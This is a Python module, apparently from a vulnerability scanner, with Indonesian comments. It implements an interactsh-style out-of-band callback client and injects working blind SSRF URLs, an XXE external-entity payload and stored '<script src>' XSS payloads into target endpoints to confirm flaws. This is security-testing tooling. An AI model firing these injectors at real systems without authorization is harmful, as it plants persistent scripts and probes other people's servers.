"""OOB (out-of-band) callback client — kompatibel protokol interactsh.

Dipakai untuk membuktikan kerentanan *blind*: blind SSRF, blind XXE, blind XSS,
blind command injection. Bila target benar-benar memproses payload, ia akan
menghubungi domain unik milik kita dan interaksi itu terbaca lewat polling.

Register memakai public-key kosong => server mengembalikan interaksi plaintext
(tidak perlu RSA/AES seperti client resmi).
"""
import base64
import json
import random
import string
import time

from core import console, log, set_module, tick

DEFAULT_SERVER = "https://oast.fun"
SERVER_POOL = ["https://oast.fun", "https://oast.pro", "https://oast.live",
               "https://oast.site", "https://oast.online", "https://oast.me"]

try:
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import padding, rsa
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    _CRYPTO = True
except Exception:      # pragma: no cover
    _CRYPTO = False


def _rand(n=20):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


class OOB:
    def __init__(self, base=DEFAULT_SERVER, timeout=12, session=None):
        self.base = base.rstrip("/")
        self.timeout = timeout
        self.session = session
        self.cid = _rand(20)
        self.secret = _rand(32)
        self.domain = None
        self.issued = {}          # full-id -> label
        self.registered = False
        self._own_session = session is None
        self._interactions = []
        self._priv = None
        self._pub_pem = None
        if _CRYPTO:
            self._priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
            pem = self._priv.public_key().public_bytes(
                serialization.Encoding.PEM,
                serialization.PublicFormat.SubjectPublicKeyInfo)
            # interactsh: kirim base64(PEM) — server base64-decode lalu parse PEM
            self._pub_pem = base64.b64encode(pem).decode()

    # ---------- infra ----------
    def _s(self):
        if self.session is None:
            import requests
            self.session = requests.Session()
            self.session.verify = False
        return self.session

    def register(self):
        set_module("oob")
        if not _CRYPTO:
            log("OOB: modul `cryptography` tidak ada — OOB dimatikan", "yellow")
            return False
        bases = [self.base] + [b for b in SERVER_POOL if b != self.base]
        last = None
        for base in bases:
            tick()
            try:
                r = self._s().post(
                    base + "/register",
                    json={"public-key": self._pub_pem or "", "secret-key": self.secret,
                          "correlation-id": self.cid},
                    timeout=self.timeout, verify=False)
            except Exception as e:
                last = f"{base}: {type(e).__name__}"
                continue
            if r is not None and r.status_code in (200, 201):
                self.base = base
                break
            last = f"{base}: {getattr(r, 'status_code', 'err')} {(r.text or '')[:60] if r is not None else ''}"
        else:
            log(f"OOB: registrasi gagal di semua server ({last})", "yellow")
            console.print("[yellow]OOB[/] registrasi gagal di semua server — dilewati")
            return False
        self.registered = True
        host = self.base.split("//")[-1]
        self.domain = f"{self.cid}.{host}"
        log(f"OOB aktif: {self.domain}", "cyan")
        console.print(f"[cyan]OOB[/] aktif · domain [bold]{self.domain}[/] "
                      f"[dim]({self.base.split('//')[-1]})[/]")
        return True

    def new_url(self, label="x", scheme="http"):
        """URL unik untuk disuntikkan; label dipakai saat korelasi."""
        uid = f"{label}{_rand(8)}"
        host = f"{uid}.{self.domain}"
        self.issued[host] = label
        return f"{scheme}://{host}/"

    def poll(self):
        if not self.registered:
            return []
        set_module("oob")
        tick()
        try:
            r = self._s().get(self.base + "/poll",
                              params={"id": self.cid, "secret": self.secret},
                              timeout=self.timeout, verify=False)
        except Exception:
            return []
        if r is None or r.status_code != 200:
            return []
        try:
            payload = r.json()
        except Exception:
            return []
        raw = payload.get("data") or []
        aes_key = self._aes_key(payload.get("aes_key"))
        out = []
        for item in raw:
            if isinstance(item, str):
                item = self._decrypt_item(item, aes_key)
                if item is None:
                    continue
            if not isinstance(item, dict):
                continue
            full = (item.get("full-id") or item.get("unique-id") or "")
            label = "unknown"
            for host, lab in self.issued.items():
                if host.split(".")[0] in full or full.startswith(host.split(".")[0]):
                    label = lab
                    break
            out.append({"label": label, "protocol": item.get("protocol", "?"),
                        "remote": item.get("remote-address", "?"),
                        "raw": (item.get("raw-request") or "")[:400],
                        "full_id": full})
        self._interactions.extend(out)
        return out

    # ---------- kripto interactsh ----------
    def _aes_key(self, b64key):
        if not (_CRYPTO and self._priv and b64key):
            return None
        try:
            raw = base64.b64decode(b64key)
            return self._priv.decrypt(
                raw, padding.OAEP(mgf=padding.MGF1(algorithm=hashes.SHA256()),
                                  algorithm=hashes.SHA256(), label=None))
        except Exception:
            return None

    def _decrypt_item(self, item, aes_key):
        """Coba JSON plaintext dulu; bila gagal, base64(AES-GCM nonce||ciphertext)."""
        try:
            return json.loads(item)
        except Exception:
            pass
        try:
            blob = base64.b64decode(item, validate=True)
        except Exception:
            return None
        if aes_key:
            try:
                plain = AESGCM(aes_key).decrypt(blob[:12], blob[12:], None)
                return json.loads(plain.decode("utf-8", "ignore"))
            except Exception:
                return None
        return None

    def wait(self, seconds=20, interval=4):
        """Poll selama `seconds` detik, kembalikan semua interaksi unik."""
        if not self.registered:
            return []
        set_module("oob")
        seen, found = set(), []
        deadline = time.time() + max(0, seconds)
        while True:
            for it in self.poll():
                key = it["full_id"] or it["raw"][:80]
                if key in seen:
                    continue
                seen.add(key)
                found.append(it)
            if time.time() >= deadline:
                break
            time.sleep(interval)
        return found

    def close(self):
        if not self.registered:
            return
        try:
            tick()
            self._s().get(self.base + "/deregister",
                          params={"id": self.cid, "secret": self.secret},
                          timeout=self.timeout, verify=False)
        except Exception:
            pass
        self.registered = False

    # ---------- korelasi ke temuan ----------
    def report(self, interactions):
        """Ubah interaksi OOB menjadi temuan confirmed."""
        from core import add_finding
        if not interactions:
            console.print("[yellow]OOB[/] tidak ada callback")
            log("OOB: tidak ada callback. Kemungkinan: (a) target tidak memproses payload, "
                "(b) target tanpa egress keluar, atau (c) server publik lambat/diblokir — "
                "coba --oob-server milik sendiri (interactsh-server)", "yellow")
            return 0
        title_map = {
            "ssrf": ("CRITICAL", "Blind SSRF (callback OOB terkonfirmasi)"),
            "xxe": ("CRITICAL", "Blind XXE (callback OOB terkonfirmasi)"),
            "xss": ("HIGH", "Blind XSS (callback OOB terkonfirmasi)"),
            "cmdi": ("CRITICAL", "Blind Command Injection (callback OOB terkonfirmasi)"),
        }
        by_label = {}
        for it in interactions:
            by_label.setdefault(it["label"], []).append(it)
        console.print(f"[green]OOB[/] {len(interactions)} callback terkonfirmasi "
                      f"({', '.join(sorted(by_label))})")
        for label, items in by_label.items():
            sev, title = title_map.get(label, ("HIGH", f"Blind callback OOB ({label})"))
            proto = items[0]["protocol"]
            remote = items[0]["remote"]
            add_finding(sev, title,
                        f"{len(items)} interaksi ({proto}) dari {remote} — payload dieksekusi target",
                        "", confidence="confirmed",
                        proof={"count": len(items), "protocol": proto, "remote": remote,
                               "raw": items[0]["raw"][:200]})
        return len(interactions)


def blind_ssrf(root, targets, session, oob, timeout=12):
    """Suntik URL OOB ke parameter mirip-SSRF; bukti menyusul via polling."""
    from core import get_params
    set_module("oob")
    names = ("url", "uri", "path", "link", "src", "href", "feed", "image", "img",
             "dest", "destination", "redirect", "callback", "host", "domain",
             "proxy", "fetch", "load", "page", "site", "addr", "address", "target")
    n = 0
    for t in targets[:16]:
        if t["param"].lower() not in names:
            continue
        u = oob.new_url("ssrf")
        base = t["url"].split("?")[0]
        qs = "&".join(f"{k}={v}" for k, v in (get_params(t["url"]) or [(t["param"], "1")]))
        sep = "&" if qs else ""
        url = f"{base}?{qs}{sep}{t['param']}={u}"
        tick()
        try:
            session.get(url, timeout=timeout, verify=False)
        except Exception:
            pass
        n += 1
    if n:
        log(f"OOB: {n} URL unik disuntik untuk blind SSRF", "cyan")
    return n


def blind_xxe(root, session, oob, timeout=12, paths=None):
    """XXE dengan external DTD/parameter entity menunjuk ke OOB."""
    set_module("oob")
    paths = paths or ["/", "/api", "/xml", "/feed", "/webhook", "/soap", "/import",
                      "/rpc", "/api/v1/xml"]
    n = 0
    for p in paths[:6]:
        url = oob.new_url("xxe")
        body = (
            '<?xml version="1.0"?>'
            f'<!DOCTYPE r [<!ENTITY % ext SYSTEM "{url}"> %ext;]>'
            '<r>vulnex</r>'
        )
        tick()
        try:
            session.post(root + p, data=body.encode(),
                         headers={"Content-Type": "application/xml"}, timeout=timeout,
                         verify=False)
        except Exception:
            pass
        n += 1
    if n:
        log(f"OOB: {n} payload XXE dikirim", "cyan")
    return n


def blind_xss(root, session, mutators, oob, timeout=12):
    """Suntik <script src=OOB> ke endpoint tulis publik (blind stored XSS)."""
    set_module("oob")
    n = 0
    for path in (mutators or [])[:6]:
        url = oob.new_url("xss")
        payload = f'<script src="{url}"></script>'
        body = {"name": "vulnex", "role": "tester", "content": payload,
                "message": payload, "comment": payload, "text": payload,
                "email": "vulnex@example.test", "rating": 5}
        tick()
        try:
            session.post(root + path, json=body, timeout=timeout, verify=False)
        except Exception:
            pass
        n += 1
    if n:
        log(f"OOB: {n} payload blind-XSS ditanam", "cyan")
    return n
class LocalOOB:
    def __init__(self, port=8999):
        self.port = port
        self.hits = []
        self.domain = f"127.0.0.1:{port}"
        self.registered = True
        self.base = f"http://{self.domain}"
        self._server = None
        self._thread = None

    def start(self):
        from http.server import BaseHTTPRequestHandler, HTTPServer
        import threading
        class Handler(BaseHTTPRequestHandler):
            log_message = lambda *a: None
            def do_GET(self):
                self.server.oob.hits.append({"protocol": "http", "remote": self.client_address[0], "raw": self.path, "full_id": self.path.strip("/")})
                self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
            def do_POST(self):
                self.do_GET()
        self._server = HTTPServer(("0.0.0.0", self.port), Handler)
        self._server.oob = self
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()
        log(f"OOB Lokal aktif: {self.base}", "cyan")
        return True

    def new_url(self, label="x", scheme="http"):
        return f"{scheme}://{self.domain}/{label}-{_rand(4)}"

    def poll(self):
        out, self.hits = self.hits, []
        return out

    def wait(self, seconds=10, interval=2):
        time.sleep(seconds)
        return self.poll()

    def close(self):
        if self._server:
            self._server.shutdown()
